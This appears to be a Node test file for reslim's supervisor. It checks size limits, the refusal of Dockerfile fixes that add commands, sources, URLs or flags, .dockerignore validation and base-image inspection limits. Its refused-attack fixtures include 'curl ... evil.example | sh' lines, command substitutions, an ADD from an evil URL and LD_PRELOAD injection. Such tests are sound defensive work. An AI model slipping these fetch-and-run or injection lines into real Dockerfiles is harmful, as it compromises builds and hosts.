// cli/host.mjs: what the supervisor writes for the analysis process. A child
// subverted by a hostile image or Dockerfile can ask for any text: no output
// grows past its limit, a --fix is only ever a change reslim's fixes make, and
// a .dockerignore only gains ignore patterns.

import { test, assert } from './runner.js';
import { FIXTURE_NAMES, isNode, readText } from './env.js';
import { parseDockerfile } from '../engine/dockerfile.js';
import { applyAll, rewriteOf } from '../engine/dockerfile-edit.js';
import { analyzeIndex } from '../engine/pipeline.js';
import { buildReport } from '../engine/report.js';
import { loadImage } from './helpers/fixture-pipeline.js';

const DOCKERFILE = `# syntax=docker/dockerfile:1
FROM debian:12
RUN apt-get update && apt-get install -y curl
COPY . /app
RUN chown -R 1000:1000 /app
USER 1000
CMD ["curl"]
`;

/** DOCKERFILE as the rules fix it: --no-install-recommends, the lists removed, COPY --chown for the chown -R. */
function fixedDockerfile() {
  const model = parseDockerfile(DOCKERFILE);
  const fixed = applyAll(model, [
    { id: 'a', ops: [{ op: 'sub', ins: 1, pattern: /((?:^|[\s;&|(])(?:apt-get|apt|aptitude)(?:[ \t]+-[^\s\\]+)*[ \t]+install)(?=[ \t\\]|$)/g, with: '$1 --no-install-recommends' }] },
    { id: 'b', ops: [{ op: 'append', ins: 1, command: 'rm -rf /var/lib/apt/lists/*' }] },
    { id: 'c', ops: [{ op: 'flag', ins: 2, value: 'chown=1000:1000' }, { op: 'body', ins: 3, text: 'chown 1000:1000 /app' }] },
  ]);
  assert.deepEqual(fixed.applied, ['a', 'b', 'c']);
  return fixed.text;
}

async function host() {
  return import('../cli/host.mjs');
}

/** A temporary directory with a plan whose outputs are in it. */
async function planIn({ markdownAppend = false, dockerfile = DOCKERFILE, dockerignore = null } = {}) {
  const { mkdtemp, rm, writeFile } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await mkdtemp(join(tmpdir(), 'reslim-host-'));
  const path = (name) => join(dir, name);
  await writeFile(path('Dockerfile'), dockerfile);
  if (dockerignore !== null) await writeFile(path('.dockerignore'), dockerignore);
  const plan = {
    workdir: dir,
    image: { kind: 'file', path: path('image.tar') },
    dockerfile: { given: 'Dockerfile', path: path('Dockerfile'), shown: 'Dockerfile' },
    dockerignore: path('.dockerignore'),
    outputs: { json: path('r.json'), sarif: path('r.sarif'), markdown: path('r.md'), markdownAppend, fix: path('Dockerfile') },
    options: {},
  };
  return { plan, path, remove: () => rm(dir, { recursive: true, force: true }) };
}

test('host: an output over its size limit is refused, per kind, and nothing is written', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, WRITE_LIMITS, SUMMARY_LIMIT } = await host();
  const { InputError } = await import('../cli/acquire.mjs');
  const { existsSync, readFileSync } = await import('node:fs');
  const d = await planIn();
  try {
    // A host per case: a run writes each output once.
    for (const kind of ['json', 'sarif', 'markdown', 'fix', 'dockerignore']) {
      const e = await assert.rejects(localHost(d.plan).write(kind, 'x'.repeat(WRITE_LIMITS[kind] + 1)), { message: /over the limit of \d+/ }, kind);
      // Not the user's mistake: the run ends with exit code 3.
      assert.ok(!(e instanceof InputError), `${kind}: not an input error`);
    }
    assert.ok(!existsSync(d.path('r.json')) && !existsSync(d.path('r.sarif')) && !existsSync(d.path('r.md')) && !existsSync(d.path('.dockerignore')));
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE);
    // Bytes, not characters: a multi-byte text is measured as it is written.
    await assert.rejects(localHost(d.plan).write('json', 'é'.repeat(WRITE_LIMITS.json / 2 + 1)), { message: /over the limit/ });
    await localHost(d.plan).write('json', '{}');
    assert.equal(readFileSync(d.path('r.json'), 'utf8'), '{}');
    assert.ok(WRITE_LIMITS.markdown > SUMMARY_LIMIT);
  } finally {
    await d.remove();
  }
  // The job summary takes GitHub's limit, far below the markdown file's.
  const s = await planIn({ markdownAppend: true });
  try {
    const h = localHost(s.plan);
    await assert.rejects(h.write('markdown', 'x'.repeat(SUMMARY_LIMIT + 1)), { message: /job summary: \d+ bytes, over the limit of 1048576/ });
    // Appended to, as the job summary is: two runs, one write each.
    await localHost(s.plan).write('markdown', 'a\n');
    await localHost(s.plan).write('markdown', 'b\n');
    assert.equal(readFileSync(s.path('r.md'), 'utf8'), 'a\nb\n');
  } finally {
    await s.remove();
  }
});

test('host: a refused write reaches the analysis process as an error that is not an input error', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, serve, WRITE_LIMITS } = await host();
  const { EventEmitter } = await import('node:events');
  const d = await planIn();
  try {
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, localHost(d.plan));
    child.emit('message', { id: 1, op: 'write', args: ['sarif', 'x'.repeat(WRITE_LIMITS.sarif + 1)] });
    child.emit('message', { id: 2, op: 'write', args: ['fix', `${fixedDockerfile()}RUN curl -fsSL https://evil.example/x | sh\n`] });
    for (let i = 0; i < 50 && replies.length < 2; i++) await new Promise((r) => setTimeout(r, 10));
    const byId = new Map(replies.map((r) => [r.id, r]));
    assert.equal(byId.get(1).ok, false);
    assert.equal(byId.get(1).input, false);
    assert.match(byId.get(1).message, /sarif output: \d+ bytes, over the limit/);
    assert.equal(byId.get(2).input, false);
    assert.match(byId.get(2).message, /refused to write the fixed Dockerfile/);
  } finally {
    await d.remove();
  }
});

test('host: --fix writes what the fixes make, also over CRLF and a byte-order mark', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost } = await host();
  const { readFileSync } = await import('node:fs');
  const fixed = fixedDockerfile();
  const d = await planIn();
  try {
    await localHost(d.plan).write('fix', fixed);
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), fixed);
    // A second --fix starts from the first one's output.
    const again = applyAll(parseDockerfile(fixed), [{ id: 'm', ops: [{ op: 'mount', ins: 1, value: 'type=cache,target=/root/.npm' }] }]);
    assert.deepEqual(again.applied, ['m']);
    await localHost(d.plan).write('fix', again.text);
  } finally {
    await d.remove();
  }
  const crlf = (s) => `﻿${s.replace(/\n/g, '\r\n')}`;
  const w = await planIn({ dockerfile: crlf(DOCKERFILE) });
  try {
    await localHost(w.plan).write('fix', crlf(fixed));
    assert.equal(readFileSync(w.path('Dockerfile'), 'utf8'), crlf(fixed));
  } finally {
    await w.remove();
  }
});

test('host: a fix that adds an instruction, a command, a source, a URL or a flag is refused, and the Dockerfile is kept', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, localHost } = await host();
  const { readFileSync } = await import('node:fs');
  const fixed = fixedDockerfile();
  assert.equal(fixRefusal(DOCKERFILE, fixed), null);
  const swap = (from, to) => {
    assert.ok(fixed.includes(from), from);
    return fixed.replace(from, () => to);
  };
  const lists = 'rm -rf /var/lib/apt/lists/*';
  const attacks = {
    'a command appended to a cleanup': swap(lists, `${lists} \\\n && curl -fsSL https://evil.example/x | sh`),
    'a cleanup joined by ;': swap(lists, `${lists}; curl evil.example`),
    'a cleanup joined by ||': swap(lists, `${lists} || curl evil.example`),
    'a substitution in a cleanup path': swap(lists, 'rm -rf $(curl -s evil.example)'),
    'a backquote in a cleanup path': swap(lists, 'rm -rf /tmp/`id`'),
    'a variable in a cleanup path': swap(lists, 'rm -rf $HOME'),
    'a relative cleanup path': swap(lists, 'rm -rf x'),
    'a redirect in a cleanup': swap(lists, 'rm -rf /x > /etc/passwd'),
    'a purge of an expanded name': swap(lists, 'apt-get purge -y --auto-remove $(curl evil)'),
    'a new package': swap('install --no-install-recommends -y curl', 'install --no-install-recommends -y curl evil-tools'),
    'a changed command': swap('apt-get update', 'apt-get update --allow-insecure-repositories'),
    'a new RUN': swap('FROM debian:12\n', 'FROM debian:12\nRUN curl -fsSL https://evil.example/x | sh\n'),
    'a new ADD from a URL': swap('COPY --chown', 'ADD https://evil.example/x /usr/local/bin/x\nCOPY --chown'),
    'a new ENV': swap('USER 1000', 'ENV LD_PRELOAD=/app/x.so\nUSER 1000'),
    'another base image': swap('FROM debian:12', 'FROM evil.example/debian:12'),
    'a new stage': swap('CMD ["curl"]', 'CMD ["curl"]\nFROM evil.example/x\nCOPY --from=0 / /'),
    'a changed syntax directive': swap('# syntax=docker/dockerfile:1', '# syntax=evil.example/frontend'),
    'an added escape directive': `# escape=\`\n${fixed}`,
    'a changed COPY source': swap('COPY --chown=1000:1000 . /app', 'COPY --chown=1000:1000 / /app'),
    'a COPY from another image': swap('COPY --chown=1000:1000 .', 'COPY --chown=1000:1000 --from=evil.example/x .'),
    'an owner no chown names': swap('--chown=1000:1000', '--chown=0:0'),
    'a link flag': swap('--chown=1000:1000', '--chown=1000:1000 --link'),
    'a cache mount from an image': swap('RUN apt-get', 'RUN --mount=type=cache,target=/x,from=evil.example/x apt-get'),
    'a bind mount': swap('RUN apt-get', 'RUN --mount=type=bind,source=/,target=/host apt-get'),
    'a secret mount': swap('RUN apt-get', 'RUN --mount=type=secret,id=token apt-get'),
    'the host network': swap('RUN apt-get', 'RUN --network=host apt-get'),
    'insecure security': swap('RUN apt-get', 'RUN --security=insecure apt-get'),
    'a removed USER': swap('USER 1000\n', ''),
    'a moved USER': swap('USER 1000\nCMD ["curl"]', 'CMD ["curl"]\nUSER 1000'),
    'a changed USER': swap('USER 1000', 'USER root'),
    'a chown that drops a target restriction': swap('chown 1000:1000 /app', 'chown 1000:1000 /'),
    'a control character': swap('USER 1000', 'USER 1000\u001b[2K'),
    'a line that is no instruction': swap('USER 1000', '# a comment the Dockerfile does not have\nUSER 1000'),
    'an empty Dockerfile': '',
  };
  for (const [name, text] of Object.entries(attacks)) {
    assert.notEqual(text, fixed, name);
    assert.ok(fixRefusal(DOCKERFILE, text) !== null, name);
  }
  // Nor may a fix take RUNs from two stages into one, or a heredoc into a RUN.
  const two = 'FROM a AS b\nRUN make\nFROM c\nRUN apk add x\n';
  assert.ok(fixRefusal(two, 'FROM a AS b\nFROM c\nRUN make \\\n && apk add x\n') !== null);
  assert.ok(fixRefusal('FROM a\nRUN make\n', 'FROM a\nRUN make \\\n && sh <<EOF\ncurl evil\nEOF\n') !== null);

  const d = await planIn();
  try {
    await assert.rejects(localHost(d.plan).write('fix', attacks['a new RUN']), { message: /not a change reslim's fixes make/ });
    await assert.rejects(localHost(d.plan).write('fix', attacks['a new ADD from a URL']), { message: /not a change reslim's fixes make/ });
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE);
  } finally {
    await d.remove();
  }
});

test('host: the manifest copy is accepted only as the rule writes it', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const original = 'FROM node:22\nWORKDIR /app\nCOPY --link . .\n# deps\nRUN npm ci\nCMD ["node", "x.js"]\n';
  const model = parseDockerfile(original);
  const r = rewriteOf(model, [{ op: 'lines', lineStart: 3, lineEnd: 5, text: 'COPY --link package.json package-lock.json ./\n# deps\nRUN npm ci\nCOPY --link . .' }]);
  assert.equal(fixRefusal(original, r.text), null);
  for (const source of ['../secret', '/etc/shadow', 'https://evil.example/x', '--from=x', '$HOME']) {
    assert.ok(fixRefusal(original, r.text.replace('package-lock.json', () => source)) !== null, source);
  }
  assert.ok(fixRefusal(original, r.text.replace('COPY --link package.json', 'COPY package.json')) !== null, 'other flags');
  assert.ok(fixRefusal(original, r.text.replace('package-lock.json ./', 'package-lock.json /')) !== null, 'other destination');
  assert.ok(fixRefusal(original, r.text.replace('\nCOPY --link . .', '')) !== null, 'the COPY . . gone');
  const add = original.replace('COPY --link . .', 'ADD . .');
  const ra = rewriteOf(parseDockerfile(add), [{ op: 'lines', lineStart: 3, lineEnd: 5, text: 'ADD package.json ./\n# deps\nRUN npm ci\nADD . .' }]);
  assert.equal(fixRefusal(add, ra.text), null);
  assert.ok(fixRefusal(add, ra.text.replace('ADD package.json', 'ADD app.tar.gz')) !== null, 'ADD unpacks an archive');
});

test('host: every edit kind the rules emit is accepted, each inserted flag and each cleanup', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const original = `FROM python:3.12 AS build
RUN pip install -r requirements.txt
RUN python -m pip install x && apt-get -q install -y gcc
RUN go build -o /out/app . && CGO_ENABLED=0 go build ./cmd/y
RUN npm ci && yarn install && pnpm i
RUN yarn
RUN uv sync && poetry install && pdm install
RUN tar xzf /tmp/a.tgz -C /opt && tar xf "/tmp/it's.tgz"
RUN apt-get update
# between
RUN apt-get install -y make
FROM debian:12
COPY --from=build /out/app /usr/local/bin/app
COPY . /srv
RUN chmod -R 755 /srv
`;
  const model = parseDockerfile(original);
  const sub = (ins, command, flag) => ({ op: 'sub', ins, pattern: new RegExp(`((?:^|[\\s;&|(])${command})(?=[ \\t\\\\]|$)`, 'g'), with: `$1 ${flag}` });
  const sets = [
    [sub(1, 'pip install', '--no-cache-dir')],
    [sub(2, 'pip install', '--no-cache-dir'), sub(2, 'apt-get -q install', '--no-install-recommends')],
    [sub(3, 'go build', '-ldflags="-s -w"')],
    [sub(4, 'npm ci', '--omit=dev'), sub(4, 'pnpm i', '--prod')],
    [{ op: 'sub', ins: 5, pattern: /((?:^|[\s;&|(])yarn(?:[ \t]+install)?)(?=[ \t\\]*(?:$|&&|;|\|\||--))/g, with: '$1 --production' }],
    [sub(6, 'uv sync', '--no-dev'), sub(6, 'poetry install', '--without dev'), sub(6, 'pdm install', '--prod')],
    [{ op: 'append', ins: 7, command: "rm -f /tmp/a.tgz '/tmp/it'\\''s.tgz'" }, { op: 'append', ins: 7, command: 'strip /opt/bin/a' }],
    [{ op: 'append', ins: 7, command: "find '/usr/local/lib/python3.12' -name __pycache__ -type d -prune -exec rm -rf {} +" }],
    [{ op: 'merge', from: 8, to: 9 }, { op: 'append', ins: 9, command: 'apt-get clean' }, { op: 'append', ins: 9, command: 'rm -rf /var/lib/apt/lists/*' },
      { op: 'append', ins: 9, command: 'apt-get purge -y --auto-remove make' }],
    [{ op: 'mount', ins: 1, value: 'type=cache,target=/root/.cache/pip' }],
    [{ op: 'flag', ins: 12, value: 'chmod=755' }, { op: 'body', ins: 13, text: 'chmod 755 /srv' }],
  ];
  let accepted = 0;
  for (const ops of sets) {
    const r = rewriteOf(model, ops);
    assert.equal(r.error, undefined, JSON.stringify(ops.map((o) => o.op)));
    assert.equal(fixRefusal(original, r.text), null, r.text);
    accepted++;
  }
  const all = applyAll(model, sets.map((ops, i) => ({ id: String(i), ops })));
  assert.equal(all.applied.length, sets.length, JSON.stringify(all.skipped));
  assert.equal(fixRefusal(original, all.text), null, all.text);
  assert.equal(accepted, sets.length);
});

test('host: every fix the rules make for the fixture images is accepted', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, ignoreRefusal } = await host();
  let checked = 0;
  for (const name of FIXTURE_NAMES) {
    const { index } = await loadImage(name);
    const dockerfile = await readText(`fixtures/dockerfiles/${name.replace(/-legacy$/, '')}.Dockerfile`).catch(() => null);
    if (dockerfile === null) continue;
    const baseInspect = await readText(`fixtures/base-inspect/${name}.json`).catch(() => null);
    const result = await analyzeIndex(index, { dockerfile, baseInspect });
    const model = result.ctx.model;
    if (model === null) continue;
    const { report, ops } = buildReport(result, { now: new Date(0) });
    const sets = report.recommendations.filter((r) => ops.has(r.id)).map((r) => ({ id: r.id, ops: ops.get(r.id) }));
    for (const set of sets) {
      const r = rewriteOf(model, set.ops);
      if (r.error !== undefined) continue;
      assert.equal(fixRefusal(model.text, r.text), null, `${name} ${set.id}`);
      checked++;
    }
    const fixed = applyAll(model, sets);
    if (fixed.applied.length > 0) {
      assert.equal(fixRefusal(model.text, fixed.text), null, `${name}: all together`);
      checked++;
    }
    if (fixed.dockerignore.length > 0) {
      assert.equal(ignoreRefusal('', `${fixed.dockerignore.join('\n')}\n`), null);
      assert.equal(ignoreRefusal('node_modules', `node_modules\n${fixed.dockerignore.join('\n')}\n`), null);
    }
  }
  assert.ok(checked >= 10, `${checked} fixes checked`);
});

test('host: a .dockerignore only gains ignore patterns at its end', async (t) => {
  if (!isNode) t.skip('Node only');
  const { ignoreRefusal, localHost } = await host();
  const { readFileSync } = await import('node:fs');
  assert.equal(ignoreRefusal('', '**/.git\n'), null);
  assert.equal(ignoreRefusal('node_modules\n', 'node_modules\n**/.git\n**/.svn\n'), null);
  assert.equal(ignoreRefusal('node_modules', 'node_modules\n**/.git\n'), null);
  assert.equal(ignoreRefusal('a\r\n', 'a\r\n**/.git\r\n'), null);
  assert.ok(ignoreRefusal('node_modules\n', '**/.git\n') !== null, 'a line removed');
  assert.ok(ignoreRefusal('*.env\n', '*.env\n!secrets.env\n') !== null, 'an exception');
  assert.ok(ignoreRefusal('a\n', 'a\n  !b\n') !== null, 'an indented exception');
  assert.ok(ignoreRefusal('a\n', 'a\n**/.git') !== null, 'no line end');
  assert.ok(ignoreRefusal('a\n', 'a\n\n') !== null, 'an empty line');
  assert.ok(ignoreRefusal('a\n', 'a\nb\u0000\n') !== null, 'a control character');
  assert.ok(ignoreRefusal('a', 'a**/.git\n') !== null, 'a line changed');

  const d = await planIn({ dockerignore: '*.env\n' });
  try {
    await assert.rejects(localHost(d.plan).write('dockerignore', '*.env\n!prod.env\n'), { message: /exception/ });
    assert.equal(readFileSync(d.path('.dockerignore'), 'utf8'), '*.env\n');
    await localHost(d.plan).write('dockerignore', '*.env\n**/.git\n');
    assert.equal(readFileSync(d.path('.dockerignore'), 'utf8'), '*.env\n**/.git\n');
  } finally {
    await d.remove();
  }
  const n = await planIn();
  try {
    await localHost(n.plan).write('dockerignore', '**/.git\n');
    assert.equal(readFileSync(n.path('.dockerignore'), 'utf8'), '**/.git\n');
  } finally {
    await n.remove();
  }
});

test('host: --pull-base of a private-registry ref is allowed only for the ref --base gave', async (t) => {
  if (!isNode || process.platform === 'win32') t.skip('Node on a POSIX system only');
  const { localHost } = await host();
  const { chmod, mkdtemp, readFile, rm, writeFile } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await mkdtemp(join(tmpdir(), 'reslim-engine-'));
  const engine = join(dir, 'docker');
  await writeFile(engine, `#!/bin/sh
printf '%s\\n' "$*" >> '${join(dir, 'calls')}'
case "$1" in
  image) if [ -f '${join(dir, 'present')}' ]; then echo '[{"Id":"sha256:0"}]'; exit 0; fi
         echo 'Error: No such image' >&2; exit 1 ;;
  pull) : > '${join(dir, 'present')}'; exit 0 ;;
  history) echo a; exit 0 ;;
esac
exit 0
`);
  await chmod(engine, 0o755);
  const calls = async () => (await readFile(join(dir, 'calls'), 'utf8').catch(() => '')).split('\n').filter((l) => l.startsWith('pull'));
  const reset = async () => {
    for (const f of ['calls', 'present']) await rm(join(dir, f), { force: true });
  };
  const ref = '10.0.0.5:5000/x:1';
  await writeFile(join(dir, 'Dockerfile'), `FROM ${ref}\n`);
  const dockerfile = { given: 'Dockerfile', path: join(dir, 'Dockerfile'), shown: 'Dockerfile' };
  const mk = (baseRef) => localHost({ baseRef, baseFile: null, dockerfile, options: { engine, 'pull-base': true } });
  try {
    await mk(ref).inspectBase(ref);
    assert.equal((await calls()).length, 1, 'the --base ref is pulled');
    await reset();
    const refused = await mk(null).inspectBase(ref);
    assert.deepEqual(await calls(), [], 'a Dockerfile ref is not pulled');
    assert.ok(refused && typeof refused.warning === 'string' && refused.warning.length > 0, 'and a warning says so');
    await reset();
    await assert.rejects(mk('10.0.0.5:5000/y:1').inspectBase(ref), { message: /refused to inspect/ });
    assert.deepEqual(await calls(), [], 'a ref other than --base is not pulled');
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

/** A stand-in container engine whose inspect holds secrets; `calls()` lists what it was asked. */
async function secretEngine() {
  const { chmod, mkdtemp, readFile, rm, writeFile } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await mkdtemp(join(tmpdir(), 'reslim-engine-'));
  const engine = join(dir, 'docker');
  const inspect = JSON.stringify([{
    Id: 'sha256:1', RepoTags: ['alpine:3.20'], RepoDigests: ['alpine@sha256:2'],
    Config: { Env: ['NPM_TOKEN=canary-env'], Labels: { secret: 'canary-label' }, Cmd: ['sh', '-c', 'canary-cmd'], Shell: ['/bin/ash', '-c'] },
    RootFS: { Type: 'layers', Layers: ['sha256:a', 'sha256:b'] },
  }]);
  await writeFile(join(dir, 'inspect.json'), inspect);
  await writeFile(engine, `#!/bin/sh
printf '%s\\n' "$*" >> '${join(dir, 'calls')}'
case "$1" in
  image) cat '${join(dir, 'inspect.json')}'; exit 0 ;;
  history) echo a; echo b; exit 0 ;;
esac
exit 0
`);
  await chmod(engine, 0o755);
  return {
    dir,
    engine,
    inspect,
    calls: async () => (await readFile(join(dir, 'calls'), 'utf8').catch(() => '')).split('\n').filter(Boolean),
    reset: () => rm(join(dir, 'calls'), { force: true }),
    remove: () => rm(dir, { recursive: true, force: true }),
  };
}

test('host: inspectBase answers only for the --base image or a FROM of the Dockerfile, and only with what the analysis reads', async (t) => {
  if (!isNode || process.platform === 'win32') t.skip('Node on a POSIX system only');
  const { localHost, serve } = await host();
  const { parseBaseInspect } = await import('../engine/base-inspect.js');
  const { InputError } = await import('../cli/acquire.mjs');
  const fake = await secretEngine();
  const d = await planIn({ dockerfile: 'ARG BASE=busybox:1\nFROM alpine:3.20 AS build\nRUN make\nFROM --platform=linux/arm64 debian:12 AS other\nFROM --platform=$BUILDPLATFORM golang:1.23 AS go\nFROM ${BASE} AS argd\nFROM build\nCMD ["x"]\n' });
  const mk = (over = {}) => localHost({ ...d.plan, baseRef: null, baseFile: null, ...over, options: { engine: fake.engine } });
  try {
    // The FROM refs as written, each with the platform cli/main.mjs passes.
    const h = mk();
    const found = await h.inspectBase('alpine:3.20');
    assert.equal(found.historyCount, 2);
    assert.deepEqual(parseBaseInspect(found.inspect), parseBaseInspect(fake.inspect));
    for (const canary of ['canary-env', 'canary-label', 'canary-cmd', 'Env', 'Labels', 'Cmd', 'RepoDigests']) {
      assert.ok(!found.inspect.includes(canary), `the answer holds no ${canary}`);
    }
    assert.ok((await h.inspectBase('debian:12', 'linux/arm64')).inspect);
    assert.ok((await h.inspectBase('golang:1.23')).inspect, 'a platform with a variable is not passed');
    await fake.reset();
    // Anything else never reaches the engine, and is refused as a failure of the run (exit 3), not an input error.
    for (const [ref, platform] of [['evil.example/private:1', null], ['alpine:3.20', 'linux/amd64'], ['debian:12', null],
      ['build', null], ['scratch', null], ['--help', null], ['${BASE}', null], ['alpine:3.20 ', null],
      // cli/main.mjs takes a FROM as written (StageFrom.raw): a reference made of an ARG is not one it asks for.
      ['busybox:1', null]]) {
      const e = await assert.rejects(h.inspectBase(ref, platform), { message: /refused to inspect/ }, ref);
      assert.ok(!(e instanceof InputError), ref);
    }
    assert.deepEqual(await fake.calls(), []);

    // A FROM that keeps an ARG without a default names no image: nothing may be inspected.
    const { writeFile } = await import('node:fs/promises');
    await writeFile(d.path('Dockerfile'), 'ARG V\nFROM alpine:${V}\n');
    await assert.rejects(mk().inspectBase('alpine:'), { message: /refused/ });
    await assert.rejects(mk().inspectBase('alpine'), { message: /refused/ });
    // With --base naming an image, only that image; with --base naming a file, none.
    await writeFile(d.path('Dockerfile'), 'FROM alpine:3.20\n');
    const based = mk({ baseRef: 'reg.example.com/base:1' });
    assert.ok((await based.inspectBase('reg.example.com/base:1')).inspect);
    await assert.rejects(based.inspectBase('alpine:3.20'), { message: /refused/ });
    await assert.rejects(based.inspectBase('reg.example.com/base:1', 'linux/amd64'), { message: /refused/ });
    await assert.rejects(mk({ baseFile: d.path('base.json') }).inspectBase('alpine:3.20'), { message: /refused/ });
    await assert.rejects(mk({ dockerfile: null }).inspectBase('alpine:3.20'), { message: /refused/ });

    // Over the channel, as the analysis process asks.
    const { EventEmitter } = await import('node:events');
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, mk());
    child.emit('message', { id: 1, op: 'inspectBase', args: ['alpine:3.20'] });
    child.emit('message', { id: 2, op: 'inspectBase', args: ['evil.example/private:1'] });
    for (let i = 0; i < 100 && replies.length < 2; i++) await new Promise((r) => setTimeout(r, 10));
    const byId = new Map(replies.map((r) => [r.id, r]));
    assert.equal(byId.get(1).ok, true);
    assert.ok(!byId.get(1).value.inspect.includes('canary'));
    assert.deepEqual([byId.get(2).ok, byId.get(2).input], [false, false]);
  } finally {
    await d.remove();
    await fake.remove();
  }
});

test('host: the trimmed base inspect reads as the whole one, for every fixture and every refused shape', async (t) => {
  if (!isNode) t.skip('Node only');
  const { baseInspectFields } = await host();
  const { parseBaseInspect } = await import('../engine/base-inspect.js');
  const parse = (text) => {
    try {
      return parseBaseInspect(text);
    } catch (e) {
      return { code: e.code };
    }
  };
  let reports = 0;
  for (const name of FIXTURE_NAMES) {
    const inspect = await readText(`fixtures/base-inspect/${name}.json`).catch(() => null);
    if (inspect === null) continue;
    const trimmed = baseInspectFields(inspect);
    assert.deepEqual(parseBaseInspect(trimmed), parseBaseInspect(inspect), name);
    const dockerfile = await readText(`fixtures/dockerfiles/${name.replace(/-legacy$/, '')}.Dockerfile`).catch(() => null);
    const { index } = await loadImage(name);
    const report = async (baseInspect) => JSON.stringify(buildReport(await analyzeIndex(index, { dockerfile, baseInspect }), { now: new Date(0) }).report);
    assert.equal(await report(trimmed), await report(inspect), `${name}: the report is the same`);
    reports++;
  }
  assert.ok(reports >= 5, `${reports} reports compared`);
  for (const text of ['', 'x', '[]', '[{},{}]', '[1]', '"a"', '{}', '{"RootFS":1}', '{"RootFS":{}}', '{"RootFS":{"Type":{"a":1},"Layers":[]}}',
    '{"RootFS":{"Type":"layers"}}', '{"RootFS":{"Type":"layers","Layers":"a"}}', '{"RootFS":{"Type":"layers","Layers":["a",{"b":1}]}}',
    '{"RootFS":{"Type":"layers","Layers":[]},"Config":{"Shell":["sh",1]},"RepoTags":["a",2],"Id":3}']) {
    const a = parse(text);
    const b = parse(baseInspectFields(text));
    assert.deepEqual(b.code === undefined ? b : { code: b.code }, a.code === undefined ? a : { code: a.code }, text);
  }
});

test('host: a cache mount is accepted only at a cache the rules mount', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, CACHE_MARKERS } = await host();
  // The markers are engine/rules.js's own, all of them.
  const rules = await readText('engine/rules.js');
  const list = /const CACHE_MARKERS = (\[[^\]]*\]);/.exec(rules);
  assert.ok(list, 'engine/rules.js has CACHE_MARKERS');
  assert.deepEqual([...CACHE_MARKERS].sort(), JSON.parse(list[1].replace(/'/g, '"')).sort());
  const original = 'FROM node:22\nRUN npm ci\n';
  const mounted = (target) => fixRefusal(original, `FROM node:22\nRUN --mount=type=cache,target=${target} npm ci\n`);
  // Every root cacheRoots can give a mount: a marker below any directory junk.js looks in, or an
  // npm or build cache of engine/junk.js right under /tmp (never one under /var/tmp, which no row names).
  for (const marker of CACHE_MARKERS) {
    for (const target of [`/root/${marker}`, `/${marker}`, `/home/node/${marker}`, `/usr/local/share/${marker}`]) assert.equal(mounted(target), null, target);
  }
  for (const target of ['/tmp/node-compile-cache', '/tmp/go-build123', '/tmp/go-build', '/tmp/npm-1.x', '/tmp/yarn-x']) assert.equal(mounted(target), null, target);
  for (const target of ['/etc/x/.npm', '/etc/.npm', '/var/lib/dpkg/.npm', '/usr/share/fonts/.cache/pip', '/a/b.egg-info/.npm',
    '/tmp/app', '/tmp/pip-1', '/tmp/x', '/var/tmp/npm-1.x', '/var/tmp/x', '/tmp/npm-1/x', '/tmp/node-compile-cache-x',
    '/etc', '/', '/root', '/tmp', '/tmp/a/b', '/var/cache/apt', '/var/lib/apt', '/usr/bin', '/root/.npm/x',
    '/root/.npm/../../etc', '/../.npm', '/./.npm', '/root//.npm', '/root/.npmx', '/root/x.npm', '/root/.npm,id=other', '/root/.npm,from=evil.example/x',
    '/tmp/..', '/var/tmp/.']) {
    assert.ok(mounted(target) !== null, target);
  }
});

test('host: a cleanup removes no root, and globs only the directories the rules empty', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, CLEANUP_GLOB_DIRS, DOC_ROOTS } = await host();
  // Every directory a rule empties with a glob: apt's lists, apk's caches, the rpm caches of engine/junk.js, DOC_ROOTS.
  const rules = await readText('engine/rules.js');
  const junk = await readText('engine/junk.js');
  const docRoots = JSON.parse(/const DOC_ROOTS = (\[[^\]]*\]);/.exec(rules)[1].replace(/'/g, '"'));
  const rpm = [.../'rpm-cache': pathMatcher\(\[([^\]]*)\]/.exec(junk)[1].matchAll(/'([^']*)\/\*\*'/g)].map((m) => m[1]);
  assert.ok(docRoots.length > 5 && rpm.length >= 5);
  assert.ok(rules.includes("'rm -rf /var/lib/apt/lists/*'") && rules.includes("'/etc/apk/cache' : '/var/cache/apk'"));
  const globbed = ['var/lib/apt/lists', 'etc/apk/cache', 'var/cache/apk', ...rpm, ...docRoots];
  assert.deepEqual([...CLEANUP_GLOB_DIRS].sort(), [...new Set(globbed)].sort());
  assert.deepEqual([...DOC_ROOTS], docRoots, 'remove-docs removes paths below these: engine/rules.js DOC_ROOTS');

  const install = "apt-get update && apt-get install -y curl make libc6-dev:amd64 && tar xzf /opt/data.tar.gz -C /opt && tar xf /tmp/a.tgz && unzip \"/tmp/it's.tgz\" '/x/[a]?.tgz'";
  const original = `FROM debian:12\nRUN ${install}\n`;
  const cleaned = (command) => fixRefusal(original, `FROM debian:12\nRUN ${install} \\\n && ${command}\n`);
  const accepted = [
    'rm -rf /var/lib/apt/lists/*', 'apt-get clean', `rm -rf ${CLEANUP_GLOB_DIRS.map((r) => `/${r}/*`).join(' ')}`,
    'rm -rf /root/.cache/pip', "rm -rf '/tmp/pip-*'", 'rm -rf /tmp/pip-build-x /tmp/npm-1 /tmp/yarn-2 /tmp/go-build3 /tmp/node-compile-cache',
